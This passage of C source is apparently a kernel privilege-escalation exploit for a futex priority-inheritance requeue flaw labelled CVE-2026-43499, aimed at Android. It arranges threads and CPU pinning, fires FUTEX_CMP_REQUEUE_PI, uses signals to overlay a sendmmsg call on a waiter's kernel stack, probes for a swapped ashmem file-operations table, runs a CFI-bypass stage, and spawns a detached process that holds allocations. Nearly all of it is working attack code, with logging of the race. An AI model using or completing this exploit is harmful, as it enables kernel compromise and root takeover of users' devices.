  pr_info("pi-futex call=owner-chain phase=exit tid=%d uaddr=%p "
          "ret=%ld errno=%d\n",
          owner_tid, (void *)&f_pi_chain, chain_ret, chain_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-futex-owner-return", owner_tid,
                           (unsigned long long)(uintptr_t)&f_pi_chain,
                           "call=owner-chain,phase=return");
#endif
#else
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
#endif
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
#if RMG_PI_DYNAMIC_ROLE_PLACEMENT
  atomic_store_explicit(&route_consumer_tid, (int)syscall(SYS_gettid),
                        memory_order_release);
#endif
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  while (!atomic_load_explicit(&route_waiter_pin_ready,
                               memory_order_acquire)) {
    usleep(1000);
  }
  int waiter_pin_errno = atomic_load(&route_waiter_pin_errno);
  if (waiter_pin_errno != 0) {
    atomic_store(&route_consumer_pin_errno, waiter_pin_errno);
    atomic_store_explicit(&route_consumer_pin_ready, 1,
                          memory_order_release);
    rmg_diag_record_placement_error(waiter_pin_errno);
    return NULL;
  }
  int pin_ok = rmg_diag_widen_and_pin_exact_cpu(
      rmg_diag_pi_consumer_cpu(), "consumer");
  int pin_errno = pin_ok ? 0 : (errno ? errno : EINVAL);
  atomic_store(&route_consumer_pin_errno, pin_errno);
  atomic_store_explicit(&route_consumer_pin_ready, 1,
                        memory_order_release);
  if (!pin_ok) {
    rmg_diag_record_placement_error(pin_errno);
    return NULL;
  }
#elif defined(RMG_DIAG_COW_CONSUMER_AFFINITY) && \
    RMG_DIAG_COW_CONSUMER_AFFINITY
  /* waiter_thread is created immediately before this thread. Wait until it
   * publishes its actual pinned CPU so the fallback cannot collide with it. */
  while (!atomic_load_explicit(&waiter_ready, memory_order_acquire)) {
    usleep(1000);
  }
  int waiter_core = atomic_load_explicit(&route_waiter_core,
                                         memory_order_acquire);
  rmg_diag_pin_consumer_with_allowed_affinity(
      RMG_DIAG_CONSUMER_CORE, waiter_core);
#else
  pin_to_core_ex(RMG_DIAG_CONSUMER_CORE,
                 atomic_load(&route_waiter_core));
#endif

  {
    int self = (int)syscall(SYS_gettid);
    struct timespec b0;
    clock_gettime(CLOCK_MONOTONIC, &b0);
    (void)sched_setattr_tid_nochange(self);
    struct timespec b1;
    clock_gettime(CLOCK_MONOTONIC, &b1);
    long long base_us = (long long)(b1.tv_sec - b0.tv_sec) * 1000000LL +
                        (b1.tv_nsec - b0.tv_nsec) / 1000LL;
    pr_info("consumer baseline self-sched_setattr us=%lld\n", base_us);
  }

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        atomic_fetch_add(&consumer_calls, 1);
        errno = 0;
        int nice = atomic_load(&consumer_nice_val) + 7;
        if (nice > 19) nice = 19;
        atomic_store(&consumer_nice_val, nice);
        struct timespec t0;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        long sched_ret = sched_setattr_tid(tid, nice);
        int sched_errno = errno;
        struct timespec t1;
        clock_gettime(CLOCK_MONOTONIC, &t1);
        long long walk_us = (long long)(t1.tv_sec - t0.tv_sec) * 1000000LL +
                            (t1.tv_nsec - t0.tv_nsec) / 1000LL;
        if (walk_us < 0) {
          walk_us = 0;
        }
        if (walk_us > 1000000LL) {
          walk_us = 1000000LL;
        }
        atomic_store(&consumer_walk_us, (int)walk_us);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        } else {
          pr_warning("consumer sched_setattr ret=%ld errno=%d tid=%d\n",
                     sched_ret, sched_errno, tid);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          extern int overlay_block_pipe[2];
          if (overlay_block_pipe[1] >= 0) {
            char c = 'X';
            syscall(SYS_write, overlay_block_pipe[1], &c, 1);
          }
          if (!getenv("READINESS_PAUSE")) {
            usleep(50000);
            syscall(SYS_tgkill, getpid(), tid, SIGUSR2);
          }
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  f_pi_sanitize = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&route_waiter_pin_ready, 0);
  atomic_store(&route_waiter_pin_errno, 0);
  atomic_store(&route_consumer_pin_ready, 0);
  atomic_store(&route_consumer_pin_errno, 0);
  atomic_store(&route_consumer_tid, 0);
  atomic_store(&route_placement_error, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&sanitize_ready, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  atomic_store(&consumer_nice_val, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

static int w32_setup_shm(void) {
  w32_shm_fd = (int)syscall(SYS_memfd_create, "w32shm", MFD_CLOEXEC);
  if (w32_shm_fd < 0) {
    pr_error("waiter32 memfd_create errno=%d\n", errno);
    return -1;
  }
  if (ftruncate(w32_shm_fd, W32_SHM_SIZE) < 0) {
    pr_error("waiter32 ftruncate errno=%d\n", errno);
    close(w32_shm_fd);
    w32_shm_fd = -1;
    return -1;
  }
  w32_shm = mmap(NULL, W32_SHM_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED,
                 w32_shm_fd, 0);
  if (w32_shm == MAP_FAILED) {
    pr_error("waiter32 mmap errno=%d\n", errno);
    close(w32_shm_fd);
    w32_shm_fd = -1;
    return -1;
  }
  memset((void *)w32_shm, 0, W32_SHM_SIZE);

  w32_f_wait = (uint32_t *)(w32_shm + W32_SHM_F_WAIT);
  w32_f_pi_target = (uint32_t *)(w32_shm + W32_SHM_F_PI_TARGET);
  w32_f_pi_chain = (uint32_t *)(w32_shm + W32_SHM_F_PI_CHAIN);
  return 0;
}

static int w32_setup_blocking_socket(void) {
  if (socketpair(AF_UNIX, SOCK_STREAM, 0, w32_stream_pair) < 0) {
    pr_error("waiter32 socketpair errno=%d\n", errno);
    return -1;
  }

  int sndbuf = 1;
  setsockopt(w32_stream_pair[0], SOL_SOCKET, SO_SNDBUF, &sndbuf,
             sizeof(sndbuf));

  /* Fill the send buffer so the next sendmmsg blocks. */
  char fill[4096];
  memset(fill, 0x42, sizeof(fill));
  for (;;) {
    int flags = MSG_DONTWAIT | MSG_NOSIGNAL;
    ssize_t n = send(w32_stream_pair[0], fill, sizeof(fill), flags);
    if (n <= 0) break;
  }

  /* Set a send timeout so the waiter32 doesn't block forever if the
   * walk doesn't unblock it. */
  struct timeval tv = {.tv_sec = 10, .tv_usec = 0};
  setsockopt(w32_stream_pair[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

  /* The sender fd must survive fork+exec (no CLOEXEC). dup it to a high
   * number to avoid collisions with the exploit's fd management. */
  int sender_fd = fcntl(w32_stream_pair[0], F_DUPFD, 800);
  if (sender_fd < 0) {
    pr_error("waiter32 dupfd sender errno=%d\n", errno);
    return -1;
  }
  close(w32_stream_pair[0]);
  w32_stream_pair[0] = sender_fd;

  /* Clear CLOEXEC on the sender fd so the child inherits it */
  fcntl(sender_fd, F_SETFD, 0);

  return 0;
}

static int w32_spawn(void) {
  /* Write overlay parameters into shared memory */
  w32_w64(W32_SHM_FAKE_TASK, (uint64_t)fake_task);
  w32_w64(W32_SHM_FAKE_LOCK, (uint64_t)fake_lock);
  w32_w32(W32_SHM_PRIO, 1);
  w32_w32(W32_SHM_SOCK_FD, (uint32_t)w32_stream_pair[0]);
  w32_w32(W32_SHM_CORE, (uint32_t)CORE);
  w32_w32(W32_SHM_OWNER_STARTED, 0);
  w32_w32(W32_SHM_OWNER_CHAIN, 0);
  w32_w32(W32_SHM_STATE, 0);

  pid_t child = fork();
  if (child < 0) {
    pr_error("waiter32 fork errno=%d\n", errno);
    return -1;
  }

  if (child == 0) {
    /* Child: dup the shm fd to fd 3 (expected by waiter32) */
    if (w32_shm_fd != 3) {
      dup2(w32_shm_fd, 3);
      close(w32_shm_fd);
    }
    /* Clear CLOEXEC on fd 3 */
    fcntl(3, F_SETFD, 0);

    /* Close fds we don't need (stderr stays for diagnostics) */
    close(w32_stream_pair[1]);

    static const char w32_path[] = "/data/local/tmp/cve-2026-43499-waiter32";
    execl(w32_path, w32_path, (char *)NULL);
    _exit(127);
  }

  w32_pid = child;
  pr_info("waiter32 spawned pid=%d\n", child);
  return 0;
}

void run_waiter32_route(void) {
  reset_main_route_state();
  atomic_store(&route_in_handler, 0);
  atomic_store(&ghost_bug_armed, 0);
  atomic_store(&waiter_futex_returned, 0);

  if (w32_setup_shm() < 0) return;
  if (w32_setup_blocking_socket() < 0) return;

  pthread_t sanitize_holder;
  f_pi_sanitize = 0;
  atomic_store(&sanitize_ready, 0);
  SYSCHK(pthread_create(&sanitize_holder, NULL, sanitize_holder_thread, NULL));
  while (!atomic_load(&sanitize_ready)) {
    usleep(1000);
  }

  if (w32_spawn() < 0) return;

  /* Wait for waiter32 to be ready (state==1, has locked f_pi_chain) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 1) break;
    usleep(1000);
  }
  if (w32_r32(W32_SHM_STATE) < 1) {
    pr_error("waiter32 did not reach ready state=%u\n",
             w32_r32(W32_SHM_STATE));
    kill(w32_pid, SIGKILL);
    return;
  }
  pid_t wpid = (pid_t)w32_r32(W32_SHM_WAITER_PID);
  atomic_store(&waiter_tid, (int)wpid);
  atomic_store(&waiter_ready, 1);
  atomic_store(&route_waiter_core, (int)CORE);
  pr_info("waiter32 ready pid=%d\n", wpid);

  /* Start the owner thread (uses shared-memory futex words) */
  pthread_t owner;
  SYSCHK(pthread_create(&owner, NULL, owner_thread_w32, NULL));
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  /* Wait for waiter32 to enter FUTEX_WAIT_REQUEUE_PI (state==2) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 2) break;
    usleep(1000);
  }
  if (w32_r32(W32_SHM_STATE) < 2) {
    pr_error("waiter32 did not reach waiting state=%u\n",
             w32_r32(W32_SHM_STATE));
    kill(w32_pid, SIGKILL);
    return;
  }
  atomic_store(&waiter_waiting, 1);
  pr_info("waiter32 in FUTEX_WAIT_REQUEUE_PI\n");

  usleep(100000);

  /* Fire the CVE: CMP_REQUEUE_PI */
  errno = 0;
  long requeue_ret = futex_op(w32_f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                              (void *)1, w32_f_pi_target, 0);
  int requeue_errno = errno;
  pr_info("CMP_REQUEUE_PI ret=%ld errno=%d (EDEADLK=%d)\n",
          requeue_ret, requeue_errno, EDEADLK);

  /* Send SIGUSR1 to the waiter32 process. The handler runs the compat
   * socketcall(SENDMMSG) overlay on the waiter's kernel stack. */
  usleep(10000);
  kill(wpid, SIGUSR1);
  pr_info("SIGUSR1 -> waiter32 pid=%d\n", wpid);

  /* Wait for the overlay to be blocking (state==4) */
  for (int i = 0; i < 5000; i++) {
    if (w32_r32(W32_SHM_STATE) >= 4) break;
    usleep(1000);
  }
  pr_info("waiter32 state=%u after SIGUSR1\n", w32_r32(W32_SHM_STATE));

  /* Start the consumer thread to fire the PI chain walk. */
  pthread_t consumer;
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_nice_val, 0);
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

  atomic_store(&main_route_delay_usec, 10000);
  atomic_store(&punch_consume_go, 1);

  /* Wait for the consumer to complete */
  for (int i = 0; i < 3000; i++) {
    if (atomic_load(&consumer_calls) > 0) break;
    usleep(1000);
  }
  usleep(200000);
  atomic_store(&punch_consume_stop, 1);

  int calls = atomic_load(&consumer_calls);
  int success = atomic_load(&consumer_success);
  pr_info("waiter32 route walk calls=%d success=%d walk_us=%d state=%u\n",
          calls, success, atomic_load(&consumer_walk_us),
          w32_r32(W32_SHM_STATE));

  /* Check for the FOPS swap */
  int route_signal = calls > 0 && success > 0;
  if (route_signal) {
    int probe_fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
    if (probe_fd >= 0) {
      char probe_buf[8] = {0};
      errno = 0;
      ssize_t probe_rd = pread(probe_fd, probe_buf, sizeof(probe_buf), 0);
      pr_info("fops probe: pread ret=%zd errno=%d\n", probe_rd, errno);
      close(probe_fd);
    }

    if (skip_cfi_stage) {
      cfi_last_step = 0;
      pr_info("skip_cfi_stage: accepting route as verified\n");
    } else if (try_cfi_stage()) {
      cfi_last_step = 0;
    } else if (!cfi_last_step) {
      cfi_last_step = 32;
    }
  } else {
    cfi_last_step = 33;
    cfi_last_errno = 0;
  }
  pr_info("waiter32 route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);

  atomic_store(&route_done, 1);

  /* Drain the blocking socket receiver to unblock waiter32's sendmmsg */
  {
    char drain[4096];
    for (int i = 0; i < 32; i++) {
      ssize_t n = recv(w32_stream_pair[1], drain, sizeof(drain),
                       MSG_DONTWAIT);
      if (n <= 0) break;
    }
  }

  /* Wait for waiter32 to exit */
  int wstatus = 0;
  for (int i = 0; i < 300; i++) {
    pid_t r = waitpid(w32_pid, &wstatus, WNOHANG);
    if (r > 0) break;
    usleep(10000);
  }
  pr_info("waiter32 exited status=%d\n", WEXITSTATUS(wstatus));

  atomic_store(&sanitize_ready, 2);
  pthread_join(sanitize_holder, NULL);
}

#if RMG_DIAG_COW_REQUIRE_CPUS_67 || RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
static int rmg_diag_cow_affinity_preflight(void);
#endif

void run_main_route_threads(void) {
  reset_main_route_state();
  atomic_store(&route_in_handler, 0);
  atomic_store(&ghost_bug_armed, 0);
  atomic_store(&waiter_futex_returned, 0);

#if (RMG_DIAG_PI_STRICT_PLACEMENT && RMG_DIAG_PI_DYNAMIC_BIG_ROLES) || \
    RMG_PI_DYNAMIC_ROLE_PLACEMENT
  /* Kernel-page reclaim can take long enough for the effective WALT mask to
   * change after the exploit-entry preflight. Pick fresh big-core roles now,
   * before creating the consumer thread, then retain the pre-trigger check. */
  __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu, -1, __ATOMIC_RELEASE);
  __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu, -1, __ATOMIC_RELEASE);
  pr_info("RMG_PI_DYNAMIC_ROLE_REFRESH phase=post-reclaim begin=1\n");
  if (!rmg_diag_pi_role_preflight(0)) {
    pr_warning("strict post-reclaim PI role preflight failed; stopping "
               "before route workers\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-role-post-reclaim-stop", 0, ENODEV);
#endif
    return;
  }
  pr_info("RMG_PI_DYNAMIC_ROLE_REFRESH phase=post-reclaim helper=%d "
          "consumer=%d pass=1\n",
          __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu, __ATOMIC_ACQUIRE),
          __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu, __ATOMIC_ACQUIRE));
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pi-role-post-reclaim-pass",
                      __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                      __ATOMIC_ACQUIRE),
                      __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                      __ATOMIC_ACQUIRE));
#endif
#endif

#if RMG_DIAG_COW_DYNAMIC_BIG_ROLES && RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
  /* The controlled-mm reclaim scan can run long enough for WALT to isolate
   * different CPUs. Re-select and pin-check roles immediately before the
   * route workers are created, after reclaim has completed. */
  pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=post-reclaim begin=1\n");
  if (!rmg_diag_cow_affinity_preflight()) {
    pr_warning("strict post-reclaim COW role preflight failed; stopping "
               "before route workers\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("cow-role-post-reclaim-stop", 0, ENODEV);
#endif
    return;
  }
  pr_info("RMG_COW_DYNAMIC_ROLE_REFRESH phase=post-reclaim helper=%d "
          "consumer=%d pass=1\n",
          rmg_diag_pi_helper_cpu(), rmg_diag_pi_consumer_cpu());
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("cow-role-post-reclaim-pass",
                      rmg_diag_pi_helper_cpu(), rmg_diag_pi_consumer_cpu());
#endif
#endif

  extern int overlay_block_pipe[2];
  if (overlay_block_pipe[0] < 0) {
    int tmp[2];
    if (pipe2(tmp, O_CLOEXEC) == 0) {
      overlay_block_pipe[0] = fcntl(tmp[0], F_DUPFD, 900);
      overlay_block_pipe[1] = fcntl(tmp[1], F_DUPFD, 900);
      close(tmp[0]);
      close(tmp[1]);
      if (overlay_block_pipe[0] < 0 || overlay_block_pipe[1] < 0) {
        overlay_block_pipe[0] = -1;
        overlay_block_pipe[1] = -1;
      }
    }
    pr_info("overlay pipe fds: %d %d\n",
            overlay_block_pipe[0], overlay_block_pipe[1]);
  }

  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = ghost_usr1_handler;
    sigemptyset(&sa.sa_mask);
    sigaddset(&sa.sa_mask, SIGUSR1);
    sa.sa_flags = SA_RESTART;
    sigaction(SIGUSR1, &sa, NULL);
  }
  {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = noop_signal_handler;
    sigaction(SIGUSR2, &sa, NULL);
  }

  pthread_t sanitize_holder;
  f_pi_sanitize = 0;
  atomic_store(&sanitize_ready, 0);
  SYSCHK(pthread_create(&sanitize_holder, NULL, sanitize_holder_thread, NULL));
  while (!atomic_load(&sanitize_ready)) {
    usleep(1000);
  }

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  while (!atomic_load_explicit(&route_waiter_pin_ready,
                               memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");
  int waiter_pin_errno = atomic_load(&route_waiter_pin_errno);
  if (waiter_pin_errno != 0) {
    pr_warning("strict role placement rejected waiter errno=%d; stopping "
               "before CMP_REQUEUE_PI\n", waiter_pin_errno);
    rmg_diag_record_placement_error(waiter_pin_errno);
    atomic_store(&route_done, 1);
    return;
  }

  while (!atomic_load_explicit(&route_consumer_pin_ready,
                               memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");
  int consumer_pin_errno = atomic_load(&route_consumer_pin_errno);
  if (consumer_pin_errno != 0) {
    pr_warning("strict role placement rejected consumer errno=%d; stopping "
               "before CMP_REQUEUE_PI\n", consumer_pin_errno);
    rmg_diag_record_placement_error(consumer_pin_errno);
    atomic_store(&route_done, 1);
    return;
  }
#endif

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
    usleep(1000);
  }

#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT
  if (!rmg_diag_pi_role_preflight(1)) {
    pr_warning("strict PI role preflight failed; stopping before "
               "CMP_REQUEUE_PI\n");
    rmg_diag_record_placement_error(ENODEV);
    atomic_store(&route_done, 1);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("pi-role-preflight-before-requeue-stop", 0, ENODEV);
#endif
    return;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("pi-role-preflight-before-requeue-pass", 0, 0);
#endif
#endif

  usleep(100000);
  errno = 0;
  long requeue_ret =
      futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
  int requeue_errno = errno;
  pr_info("CMP_REQUEUE_PI ret=%ld errno=%d (EDEADLK=%d)\n",
          requeue_ret, requeue_errno, EDEADLK);

  if (requeue_ret == -1 && requeue_errno == EDEADLK) {
    atomic_store(&ghost_bug_armed, 1);
    int wtid = atomic_load(&waiter_tid);
    usleep(10000);
    long kr = syscall(SYS_tgkill, getpid(), wtid, SIGUSR1);
    pr_info("SIGUSR1 -> waiter tid=%d ret=%ld\n", wtid, kr);
  }

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  /* Save the syscall result after signaling, so durable I/O does not delay
   * the wake that exercises the requeue-waiter path. */
  char requeue_result_text[80];
  snprintf(requeue_result_text, sizeof(requeue_result_text),
           "ret=%ld,errno=%d,target=waiter_thread", requeue_ret,
           requeue_errno);
  unsigned long long requeue_value =
      requeue_ret < 0 ? (unsigned long long)(-requeue_ret)
                      : (unsigned long long)requeue_ret;
  rmg_diag_checkpoint_text("cmp-requeue-pi-result", requeue_value,
                           (unsigned long long)requeue_errno,
                           requeue_result_text);
#endif

  while (!atomic_load(&route_done)) {
    if (atomic_exchange(&pipe_prepare_request, 0)) {
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("pipe-prepare-request", getpid(), 0);
#endif
      pipebuf_page_base = prepare_pipe_buffer_page();
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      rmg_diag_checkpoint("pipe-prepare-return", pipebuf_page_base, 0);
#endif
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(10000);
  }

  atomic_store(&sanitize_ready, 2);
  pthread_join(sanitize_holder, NULL);
}

static pid_t spawn_allocation_keeper(void) {
  pid_t child = SYSCHK(fork());
  if (child != 0) {
    return child;
  }

  syscall(SYS_prctl, PR_SET_PDEATHSIG, 0, 0, 0, 0);
  syscall(SYS_prctl, PR_SET_NAME, "cve43499-hold", 0, 0, 0);
  syscall(SYS_setsid);

  int null_fd = (int)syscall(
      SYS_openat, AT_FDCWD, "/dev/null", O_RDWR | O_CLOEXEC, 0);
  if (null_fd >= 0) {
    for (int fd = STDIN_FILENO; fd <= STDERR_FILENO; fd++) {
      if (null_fd != fd) {
        syscall(SYS_dup3, null_fd, fd, 0);
      }
    }
    if (null_fd > STDERR_FILENO) {
      syscall(SYS_close, null_fd);
    }
  } else {
    syscall(SYS_close, STDIN_FILENO);
    syscall(SYS_close, STDOUT_FILENO);
    syscall(SYS_close, STDERR_FILENO);
  }

  struct timespec hold = {
    .tv_sec = 86400,
    .tv_nsec = 0,
  };
  for (;;) {
    syscall(SYS_nanosleep, &hold, NULL);
  }
}

#if RMG_DIAG_COW_REQUIRE_CPUS_67 || RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY
#error "COW affinity preflight is restricted to COW-only diagnostics"
#endif
#if RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT && \
    (!RMG_DIAG_COW_DYNAMIC_BIG_ROLES || !RMG_DIAG_COW_STRICT_PLACEMENT)
#error "role-aware CPU preflight requires strict dynamic COW-only diagnostics"
#endif
static unsigned long long rmg_diag_affinity_mask64(const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static void rmg_diag_log_proc_status(const char *label, const char *path,
                                     int full_status) {
  static const char *const fields[] = {
      "Name:", "State:", "Tgid:", "Pid:", "PPid:", "Uid:", "Gid:",
      "Cpus_allowed:", "Cpus_allowed_list:", "Mems_allowed_list:",
      "CapEff:", "NoNewPrivs:", "Seccomp:", "Seccomp_filters:",
      "NSpid:", NULL};
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_COW_CPU_STATUS label=%s path=%s open_errno=%d\n", label,
               path, errno);
    return;
  }

  char line[512];
  errno = 0;
  pr_info("RMG_COW_CPU_STATUS_BEGIN label=%s path=%s\n", label, path);
  while (fgets(line, sizeof(line), fp) != NULL) {
    int include = full_status;
    for (size_t i = 0; !include && fields[i] != NULL; i++) {
      if (strncmp(line, fields[i], strlen(fields[i])) == 0)
        include = 1;
    }
    if (include) {
      line[strcspn(line, "\r\n")] = '\0';
      pr_info("RMG_COW_CPU_STATUS label=%s %s\n", label, line);
    }
  }
  int read_errno = errno;
  if (ferror(fp))
    pr_warning("RMG_COW_CPU_STATUS label=%s path=%s read_errno=%d\n", label,
               path, read_errno);
  fclose(fp);
  pr_info("RMG_COW_CPU_STATUS_END label=%s path=%s\n", label, path);
}

static void rmg_diag_log_proc_cgroup(const char *label, const char *path) {
  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_COW_CPU_CGROUP label=%s path=%s open_errno=%d\n", label,
               path, errno);
    return;
  }

  char line[512];
  errno = 0;
  pr_info("RMG_COW_CPU_CGROUP_BEGIN label=%s path=%s\n", label, path);
  while (fgets(line, sizeof(line), fp) != NULL) {
    line[strcspn(line, "\r\n")] = '\0';
    pr_info("RMG_COW_CPU_CGROUP label=%s %s\n", label, line);
  }
  int read_errno = errno;
  if (ferror(fp))
    pr_warning("RMG_COW_CPU_CGROUP label=%s path=%s read_errno=%d\n", label,
               path, read_errno);
  fclose(fp);
  pr_info("RMG_COW_CPU_CGROUP_END label=%s path=%s\n", label, path);
}

static void rmg_diag_log_sched_affinity(const char *label, pid_t pid) {
  cpu_set_t mask;
  CPU_ZERO(&mask);
  errno = 0;
  int ret = sched_getaffinity(pid, sizeof(mask), &mask);
  int saved_errno = ret == 0 ? 0 : errno;
  unsigned long long bits = ret == 0 ? rmg_diag_affinity_mask64(&mask) : 0;
  pr_info("RMG_COW_CPU_SCHED_AFFINITY label=%s pid=%ld result=%d "
          "errno=%d mask=%016llx\n",
          label, (long)pid, ret, saved_errno, bits);
}

#if defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
    RMG_DIAG_COW_PARENT_AFFINITY_ONLY
static int rmg_diag_read_proc_ppid(pid_t pid, pid_t *ppid_out) {
  char path[64];
  int path_len = snprintf(path, sizeof(path), "/proc/%ld/status", (long)pid);
  if (path_len <= 0 || (size_t)path_len >= sizeof(path)) {
    pr_warning("RMG_COW_CPU_CHAIN_PPARENT pid=%ld error=path\n", (long)pid);
    return 0;
  }

  FILE *fp = fopen(path, "r");
  if (fp == NULL) {
    pr_warning("RMG_COW_CPU_CHAIN_PPARENT pid=%ld path=%s open_errno=%d\n",
               (long)pid, path, errno);
    return 0;
  }

  char line[256];
  int found = 0;
  while (fgets(line, sizeof(line), fp) != NULL) {
    int parent_pid = -1;
    if (sscanf(line, "PPid:%d", &parent_pid) == 1 && parent_pid >= 0) {
      *ppid_out = (pid_t)parent_pid;
      found = 1;
      break;
    }
  }
  int read_errno = errno;
  if (ferror(fp))
    pr_warning("RMG_COW_CPU_CHAIN_PPARENT pid=%ld path=%s read_errno=%d\n",
               (long)pid, path, read_errno);
  fclose(fp);
  if (!found)
    pr_warning("RMG_COW_CPU_CHAIN_PPARENT pid=%ld path=%s field_missing=PPid\n",
               (long)pid, path);
  return found;
}

static void rmg_diag_log_parent_affinity_chain(pid_t first_pid) {
  pr_info("RMG_COW_CPU_CHAIN_BEGIN first_pid=%ld max_depth=8\n",
          (long)first_pid);
  pid_t pid = first_pid;
  for (int depth = 0; depth < 8 && pid > 1; depth++) {
    char label[32];
    char status_path[64];
    char cgroup_path[64];
    pid_t parent_pid = -1;
    int label_len = snprintf(label, sizeof(label), "chain%d", depth);
    int status_len = snprintf(status_path, sizeof(status_path),
                              "/proc/%ld/status", (long)pid);
    int cgroup_len = snprintf(cgroup_path, sizeof(cgroup_path),
                              "/proc/%ld/cgroup", (long)pid);
    int parent_read = rmg_diag_read_proc_ppid(pid, &parent_pid);
    pr_info("RMG_COW_CPU_CHAIN_STEP depth=%d pid=%ld ppid=%ld "
            "ppid_read=%d\n",
            depth, (long)pid, (long)parent_pid, parent_read);
    if (label_len <= 0 || (size_t)label_len >= sizeof(label) ||
        status_len <= 0 || (size_t)status_len >= sizeof(status_path) ||
